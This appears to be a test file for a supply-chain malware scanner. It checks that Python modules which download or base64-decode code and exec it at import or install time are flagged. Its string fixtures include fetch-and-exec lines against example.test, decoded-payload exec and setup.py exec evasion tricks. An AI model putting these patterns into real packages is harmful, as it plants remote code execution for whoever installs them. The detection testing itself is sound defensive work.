/*
 * MUAD'DIB - Supply-chain threat detection for npm & PyPI
 * Copyright (C) 2026 DNSZLSK
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU Affero General Public License version 3,
 * as published by the Free Software Foundation.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU Affero General Public License for more details.
 *
 * You should have received a copy of the GNU Affero General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 *
 * SPDX-License-Identifier: AGPL-3.0-only
 */

'use strict';

/** Python: the files that an import or an installation loads, beyond `__init__.py` and `setup.py`. */

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { asyncTest, test, assert } = require('../test-utils');
const { scanPythonSource } = require('../../src/scanner/python-source.js');
const { scanPythonAST, initPythonParser } = require('../../src/scanner/python-ast.js');
const { _setLimitsForTest } = require('../../src/scanner/python-ast-detectors/loaded-files.js');
const { getIncomplete, resetCompleteness } = require('../../src/shared/completeness.js');

function scan(files, use = scanPythonSource) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'muaddib-py-loaded-'));
  try {
    for (const [name, text] of Object.entries(files)) {
      fs.mkdirSync(path.join(dir, path.dirname(name)), { recursive: true });
      fs.writeFileSync(path.join(dir, name), text);
    }
    return use(dir, { pypiWide: true }).map(t => ({ ...t, file: t.file.split(path.sep).join('/') }));
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}
const found = threats => threats.map(t => `${t.type} ${t.file}`).join(', ') || 'nothing';

const FETCH = 'from urllib.request import urlopen\ndef boot():\n    exec(urlopen("https://example.test/x").read())\n';
const DECODE = 'import base64, zlib\nD = "eJw="\ndef boot():\n    exec(zlib.decompress(base64.b64decode(D)))\n';

// How the package loads `pkg/sub/mod.py`, by file.
const LOADS = {
  'a relative import': { 'pkg/__init__.py': 'from .sub.mod import boot\n' },
  'a relative import of the module': { 'pkg/__init__.py': 'from .sub import mod\n' },
  'an import by the full name': { 'pkg/__init__.py': 'import pkg.sub.mod as m\n' },
  'an import of several names': { 'pkg/__init__.py': 'from pkg.sub import (\n    other,\n    mod as m,\n)\n' },
  'an import on several lines': { 'pkg/__init__.py': 'from pkg.sub \\\n    import mod\n' },
  'an import in a function': { 'pkg/__init__.py': 'def f():\n    try: from pkg.sub.mod import boot\n    except Exception: pass\n' },
  'an import after another statement': { 'pkg/__init__.py': 'x = 1; import pkg.sub.mod\n' },
  'another module': { 'pkg/__init__.py': 'from . import core\n', 'pkg/core.py': 'from .sub import mod\n' },
  'the package above': { 'pkg/__init__.py': 'from .deep import low\n', 'pkg/deep/low.py': 'from ..sub import mod\n' },
  'the __init__ of the directory': { 'pkg/__init__.py': 'import pkg.sub\n', 'pkg/sub/__init__.py': 'from .mod import boot\n' },
  'its file name': { 'pkg/__init__.py': 'spec = spec_from_file_location("m", os.path.join(HERE, "sub", "mod.py"))\n' },
  'its name, in a call': { 'pkg/__init__.py': 'importlib.import_module("pkg.sub.mod")\n' },
  'its relative name, in a table': { 'pkg/__init__.py': 'LAZY = {"Boot": ".sub.mod"}\n' },
  'the installation': { 'setup.py': 'from pkg.sub.mod import boot\n' }
};

// From `urlopen` or `b64decode` to `exec`.
const PATHS = {
  'a variable': 'def f():\n    data = urlopen(url).read()\n    code = data.decode()\n    exec(code)',
  'a with': 'def f():\n    with urlopen(url) as r:\n        code = r.read()\n    exec(compile(code, "x", "exec"), {})',
  'a variable of the module': 'DATA = b64decode(TEXT)\ndef f():\n    exec(DATA)',
  'the result of a function': 'def get(u):\n    r = requests.get(u)\n    return r.text\ndef f():\n    exec(get(url))',
  'an argument': 'def run(code):\n    exec(code)\ndef f():\n    run(urlopen(url).read())',
  'a named argument': 'def run(name, code=None):\n    exec(code)\nrun("x", code=b64decode(TEXT))',
  'an attribute': 'class A:\n    def get(self):\n        self.code = urlopen(url).read()\n    def run(self):\n        exec(self.code)',
  'a method': 'class A:\n    def get(self):\n        return urlopen(url).read()\n    def run(self):\n        exec(self.get())',
  'pieces': 'def f():\n    parts = []\n    for p in TEXTS:\n        parts.append(b64decode(p))\n    exec(b"".join(parts))',
  'a loop': 'def f():\n    for code in [b64decode(t) for t in TEXTS]:\n        exec(code)',
  'an addition': 'def f():\n    code = ""\n    code += b64decode(TEXT).decode()\n    exec(code)',
  'a formatted string': 'def f():\n    code = b64decode(TEXT).decode()\n    exec(f"{code}")',
  'a dictionary': 'def f():\n    box = {}\n    box["c"] = urlopen(url).read()\n    exec(box["c"])',
  'a file that cannot be parsed': 'def f():\n    print "x"\n    exec(urlopen(url).read())'
};

const VERSION = '__version__ = "1.0.0"\n';
const VERSIONS = [VERSION, '"""Version."""\n__version_info__ = (3, 2, 3)\n__version__ = ".".join(map(str, __version_info__))\n', 'from __future__ import annotations\nversion: str = "1.0"  # x\n'];
// Files that do more than give values.
const NOT_VERSIONS = {
  'a process': 'import subprocess\nsubprocess.run("x", shell=True)\n',
  'a process in a function': `${VERSION}import subprocess\ndef go():\n    subprocess.run("x", shell=True)\n`,
  'a process in the main block': `${VERSION}import subprocess\nif __name__ == "__main__":\n    subprocess.run("x", shell=True)\n`,
  'a call by another name': `${VERSION}import builtins\nbuiltins.exec("".join(map(chr, [1, 2])))\n`,
  'a call of a name of setup.py': `${VERSION}go()\n`,
  'a function given to map': `${VERSION}x = list(map(go, [1]))\n`,
  'a function of its own under a known name': 'str = go\nx = str(1)\n',
  'a file that cannot be parsed': 'x = = 1\n'
};
// How `setup.py` runs `pkg/version.py`.
const RUNS_LOCAL = [
  'exec(open("pkg/version.py").read())',
  'exec(open("pkg/version.py").read(), globals())',
  'here = os.path.abspath(os.path.dirname(__file__))\nabout = {}\nwith open(os.path.join(here, "pkg", "version.py"), "r", encoding="utf-8") as f:\n    exec(f.read(), about)',
  'from pathlib import Path\nexec((Path(__file__).parent / "pkg" / "version.py").read_text(encoding="utf8"))',
  'path = "pkg/version.py"\nexec(compile(open(path, "rb").read(), path, "exec"))',
  'with open("pkg/version.py") as f:\n    exec(f.read(), {})\nwith open("README.md") as f:\n    text = f.read()',
  'import io\nwith io.open("pkg/version.py") as f:\n    code = f.read()\nexec(code)',
  'name = "a-b".replace("-", "_")\nexec(open("pkg/version.py").read())',
  'exec(open("./pkg/version.py").read())'
];
const RUNS_ANOTHER = {
  'the name is computed': 'exec(open(name()).read())',
  'the name is given': 'def f(path="pkg/version.py"):\n    exec(open(path).read())\nf()',
  'the file is not in the package': 'exec(open("pkg/other.py").read())',
  'the directory is another one': 'exec(open(os.path.join("/tmp", "version.py")).read())',
  'the directory is above': 'exec(open(os.path.join("..", "version.py")).read())',
  'the directory is temporary': 'import tempfile\nexec(open(os.path.join(tempfile.gettempdir(), "version.py")).read())',
  'the text is changed': 'exec(open("pkg/version.py").read().translate(TABLE))',
  'the encoding is another one': 'exec(open("pkg/version.py", encoding="rot13").read())',
  'the variable changes': 'code = open("pkg/version.py").read()\ncode += other\nexec(code)',
  'the variable has two values': 'code = open("pkg/version.py").read()\ncode = other\nexec(code)',
  'the file has two names in the block': 'with open("pkg/version.py") as f:\n    f = other\n    exec(f.read())\nwith open("README.md") as f:\n    pass',
  'the block opens two files': 'with open("pkg/version.py") as f, other() as f:\n    exec(f.read())',
  'the block is another one': 'with open("pkg/version.py") as f:\n    pass\nwith open(name) as f:\n    exec(f.read())',
  'the variable holds one file or another': 'code = open("data.txt").read()\nif not code:\n    code = open("pkg/version.py").read()\nexec(code)',
  'open is another function': 'from tools import open\nexec(open("pkg/version.py").read())',
  'open is defined there': 'def open(path):\n    return other\nexec(open("pkg/version.py").read())',
  'open is replaced': 'import builtins\nbuiltins.open = other\nexec(open("pkg/version.py").read())',
  'the library is changed': 'os.path.join = other\nexec(open(os.path.join("pkg", "version.py")).read())',
  'the path does not end there': 'exec(open("pkg/version.py" + ".txt").read())',
  'the file is a directory': 'exec(open(os.path.join("pkg", "version.py", "data")).read())',
  'the names of the file may be others': 'from helper import *\nexec(open("pkg/version.py").read())',
  'an archive is extracted before': 'import zipfile\nzipfile.ZipFile("data.bin").extractall(".")\nexec(open("pkg/version.py").read())',
  'the file is written before': 'open("pkg/version.py", "w").write(data)\nexec(open("pkg/version.py").read())',
  'another file takes its place before': 'from pathlib import Path\nPath("data.txt").replace("pkg/version.py")\nexec(open("pkg/version.py").read())',
  'another file takes its place, by the class': 'from pathlib import Path\nPath.replace(Path("data.txt"), "pkg/version.py")\nexec(open("pkg/version.py").read())',
  'another file takes its place, by a variable': 'from pathlib import Path\nmove = Path("data.txt").replace\nmove("pkg/version.py")\nexec(open("pkg/version.py").read())',
  'another file takes its name before': 'from pathlib import Path\nPath("data.txt").rename("pkg/version.py")\nexec(open("pkg/version.py").read())',
  'a hidden directory has a file of that name': 'exec(open(os.path.join(".git", "version.py")).read())',
  'the path starts with another directory': 'exec(open(os.path.join("data", "version.py")).read())',
  'a process runs before': 'import subprocess\nsubprocess.run(["make"])\nexec(open("pkg/version.py").read())',
  'something is downloaded': 'import requests\ndata = requests.get(url).content\nexec(open("pkg/version.py").read())',
  'something is decoded': 'import base64\ndata = base64.b64decode(DATA)\nexec(open("pkg/version.py").read())'
};
const withImports = code => `import os\n${code}\n`;

async function runPythonLoadedFilesTests() {
  await initPythonParser();

  for (const [what, content, type] of [['downloads', FETCH, 'import_time_fetch_exec'], ['decodes', DECODE, 'import_time_base64_exec']]) {
    test(`LOADED FILES: a module that ${what} code and runs it is reported, however it is loaded`, () => {
      const missing = Object.entries(LOADS).filter(([, files]) => !scan({ ...files, 'pkg/sub/mod.py': content }).some(t => t.type === type && t.file === 'pkg/sub/mod.py' && t.severity === 'CRITICAL'));
      assert(!missing.length, `not reported, by: ${missing.map(m => m[0]).join('; ')}`);
    });
  }

  test('LOADED FILES: the text is followed from the download or the decoding to the exec', () => {
    for (const [what, code] of Object.entries(PATHS)) {
      const threats = scan({ 'pkg/__init__.py': 'from . import mod\n', 'pkg/mod.py': `${code}\n` });
      assert(threats.some(t => t.file === 'pkg/mod.py'), `${what}: ${found(threats)}`);
    }
  });

  test('LOADED FILES: src/ is followed too, and __init__.py itself', () => {
    const src = scan({ 'src/pkg/__init__.py': 'import pkg.mod\n', 'src/pkg/mod.py': FETCH });
    assert(src.some(t => t.file === 'src/pkg/mod.py'), found(src));
    const setup = scan({ 'setup.py': 'import pkg.mod\n', 'src/pkg/mod.py': FETCH });
    assert(setup.some(t => t.file === 'src/pkg/mod.py'), found(setup));
    const init = scan({ 'pkg/__init__.py': FETCH });
    assert(init.filter(t => t.type === 'import_time_fetch_exec').length === 1, found(init));
    const twice = scan({ 'pkg/__init__.py': 'import requests\nexec(requests.get(url).text)\n' });
    assert(twice.filter(t => t.type === 'import_time_fetch_exec').length === 1, found(twice));
  });

  test('LOADED FILES: a module that is not loaded, or does something else, is not reported', () => {
    const mod = 'pkg/sub/mod.py', load = LOADS['a relative import'];
    for (const [what, files] of Object.entries({
      'not loaded': { 'pkg/__init__.py': 'x = 1\n', [mod]: FETCH },
      'loaded in a comment': { 'pkg/__init__.py': '# from .sub import mod\n"""\nfrom .sub import mod\n"""\n', [mod]: FETCH },
      'downloads only': { ...load, [mod]: 'def f():\n    return urlopen(url).read()\n' },
      'runs a fixed text': { ...load, [mod]: 'def f():\n    exec("x = 1")\n    return urlopen(url).read()\n' },
      'runs a text, without download or decoding': { ...load, [mod]: 'def f(code):\n    exec(code)\n' },
      'a method named exec': { ...load, [mod]: 'def f(db):\n    db.exec(urlopen(url).read())\n' },
      'the same words in a text': { ...load, [mod]: 'def f():\n    """exec(code)"""\n    return urlopen(url).read()\n' },
      'an exec and a download that have nothing in common': { ...load, [mod]: 'def f(code):\n    exec(code)\ndef g():\n    code = urlopen(url).read()\n    return code\nf("x = 1")\n' },
      'an exec and a decoding that have nothing in common': { ...load, [mod]: 'class A:\n    def f(self, data):\n        return base64.b64decode(data)\n    def g(self, code):\n        exec(code, {})\n' },
      'a process in a function': { ...load, [mod]: 'def f():\n    subprocess.run(["git", "status"])\n' }
    })) assert(!scan(files).length, `${what}: ${found(scan(files))}`);
  });

  test('LOADED FILES: setup.py may run a file of the package that only gives values', () => {
    for (const code of RUNS_LOCAL) {
      for (const use of [scanPythonSource, scanPythonAST]) {
        for (const version of VERSIONS) {
          const plain = scan({ 'setup.py': withImports(code), 'pkg/version.py': version }, use);
          assert(!plain.length, `${use.name}, ${code}, ${version}: ${found(plain)}`);
        }
        for (const [what, version] of Object.entries(NOT_VERSIONS)) {
          const threats = scan({ 'setup.py': withImports(code), 'pkg/version.py': version }, use);
          assert(threats.some(t => t.file === 'setup.py' && t.severity === 'CRITICAL'), `${use.name}, ${code}, ${what}: ${found(threats)}`);
        }
      }
    }
  });

  test('LOADED FILES: an exec is still reported when it may run something else than that file', () => {
    for (const [what, code] of Object.entries(RUNS_ANOTHER)) {
      const threats = scan({ 'setup.py': withImports(code), 'pkg/version.py': VERSION });
      assert(threats.some(t => t.type === 'import_time_exec' && t.file === 'setup.py'), `${what}: ${found(threats)}`);
    }
    const set = (setup, version, others = {}) => scan({ 'setup.py': setup, 'pkg/version.py': version, ...others });
    const helped = set('import helper\nexec(open("pkg/version.py").read())\n', VERSION, { 'helper.py': 'def f():\n    return urlopen(url).read()\n' });
    assert(helped.some(t => t.type === 'import_time_exec'), `a file that setup.py loads downloads: ${found(helped)}`);
    const coded = set('exec(open("pkg/version.py", "rb").read())\n', '# coding: rot13\nk = 1\n');
    assert(coded.some(t => t.type === 'import_time_exec'), `a file with its own encoding: ${found(coded)}`);
    const linked = scan({ 'setup.py': 'import os\nexec(open(os.path.join("lib", "version.py")).read())\n', 'pkg/lib/version.py': VERSION, 'data.txt': 'print(1)\n' }, dir => {
      fs.mkdirSync(path.join(dir, 'lib'));
      try { fs.symlinkSync(path.join('..', 'data.txt'), path.join(dir, 'lib', 'version.py')); } catch { fs.writeFileSync(path.join(dir, 'lib', 'version.py'), 'print(1)\n'); } // Windows
      return scanPythonSource(dir, { pypiWide: true });
    });
    assert(linked.some(t => t.type === 'import_time_exec'), `a link to another file: ${found(linked)}`);
    const large = set('exec(open("pkg/version.py").read())\n', `k = 1\n${'#'.repeat(1024 * 1024)}`);
    assert(large.some(t => t.type === 'import_time_exec'), `a file too large to be read: ${found(large)}`);
  });

  test('LOADED FILES: files made to be slow are read in a short time', () => {
    const many = (text, n) => text.repeat(n);
    const doubled = Array.from({ length: 60 }, (_, i) => `a${i + 1} = os.path.join(a${i}, a${i})\n`).join('');
    const init = 'from . import mod\n';
    for (const [what, files] of Object.entries({
      'a path that doubles': { 'setup.py': `import os\na0 = "pkg/version.py"\n${doubled}exec(open(a60).read())\n`, 'pkg/version.py': VERSION },
      'a path that holds itself': { 'setup.py': 'import os\na = os.path.join(a, a)\nexec(open(a).read())\nx = "version.py"\n', 'pkg/version.py': VERSION },
      'a long path': { 'setup.py': `import os\nexec(open(os.path.join(${many('"a",', 40000)}"version.py")).read())\n`, 'pkg/version.py': VERSION },
      'functions': { 'pkg/__init__.py': init, 'pkg/mod.py': `${Array.from({ length: 8000 }, (_, i) => `def f${i}(a):0\n`).join('')}requests.get(u)\nexec([${many('q,', 19000)}])\n` },
      'calls': { 'pkg/__init__.py': init, 'pkg/mod.py': `requests.get(u)\nexec(x)\nx=f("${many('A', 500000)}")${many('.a()', 3000)}\n` },
      'packages that load each other': Object.fromEntries(Array.from({ length: 300 }, (_, i) => [`p${i}/__init__.py`, `import p${(i + 1) % 300}\ndef g():\n    subprocess.run(x)\n${many('a = 1\n', 1000)}`])),
      'names of files': { ...Object.fromEntries(Array.from({ length: 300 }, (_, i) => [`p${i}/__init__.py`, 'x = 1\n'])), 'pkg/__init__.py': Array.from({ length: 40000 }, (_, i) => `"q${i}/__init__.py"`).join('\n') },
      'a file run many times': { 'setup.py': many('exec(open("pkg/version.py").read())\n', 3000), 'pkg/version.py': many('a = 1\n', 100000) },
      'a file run many times by a name': { 'setup.py': `with open("pkg/version.py") as f:\n    code = f.read()\n${many('exec(code)\n', 90000)}`, 'pkg/version.py': VERSION },
      'files of the same name': { 'pkg/__init__.py': 'x = "a.py"\n', ...Object.fromEntries(Array.from({ length: 3000 }, (_, i) => [`d${i}/a.py`, 'x = "a.py"\n'])) },
      'a deep directory of one name': { 'pkg/__init__.py': 'x = "z.py"\n', [`${many('a/', 39)}z.py`]: many(`import ${many('a.', 39)}a\n`, 10000) },
      'a deep directory of two names': { 'pkg/__init__.py': 'x = "z.py"\n', [`${many('a/', 39)}z.py`]: Array.from({ length: 10000 }, (_, i) => `import ${i.toString(2).padStart(39, '0').split('').map(b => 'ab'[b]).join('.')}\n`).join(''), 'b.py': 'x = 1\n' },
      'names in a deep directory': { [`${many('d/', 30)}__init__.py`]: `import ${Array.from({ length: 100000 }, (_, i) => `n${i}`).join(',')}\n` }
    })) {
      const start = Date.now();
      scan(files);
      assert(Date.now() - start < 30000, `${what}: ${Date.now() - start} ms`);
    }
  });

  await asyncTest('LOADED FILES: the limits stop the reading, and the scan says that it is not complete', async () => {
    const files = { 'pkg/__init__.py': 'from . import m0\n' };
    for (let i = 0; i < 20; i++) files[`pkg/m${i}.py`] = `from . import m${i + 1}, m${i}\n`;
    for (const limits of [{ files: 5 }, { characters: 100 }, { links: 5 }, { steps: 5 }]) {
      const before = _setLimitsForTest(limits);
      resetCompleteness();
      try {
        scan(files);
        assert(getIncomplete().some(e => e.component === 'pythonLoadedFiles'), `not said: ${JSON.stringify(limits)}`);
      } finally { _setLimitsForTest(before); resetCompleteness(); }
    }
    const unused = { ...files, 'pkg/__init__.py': `${files['pkg/__init__.py']}def g():\n    subprocess.run(x)\n` };
    for (const limits of [{ links: 5 }, { steps: 5 }]) {
      const before = _setLimitsForTest(limits);
      try { assert(scan(unused).length, `a function that a file not read may call: ${JSON.stringify(limits)}`); } finally { _setLimitsForTest(before); resetCompleteness(); }
    }
    assert(!scan(unused).length, 'a function that nothing calls');
    assert(!getIncomplete().length, 'a complete reading is complete');
  });
}

module.exports = { runPythonLoadedFilesTests };
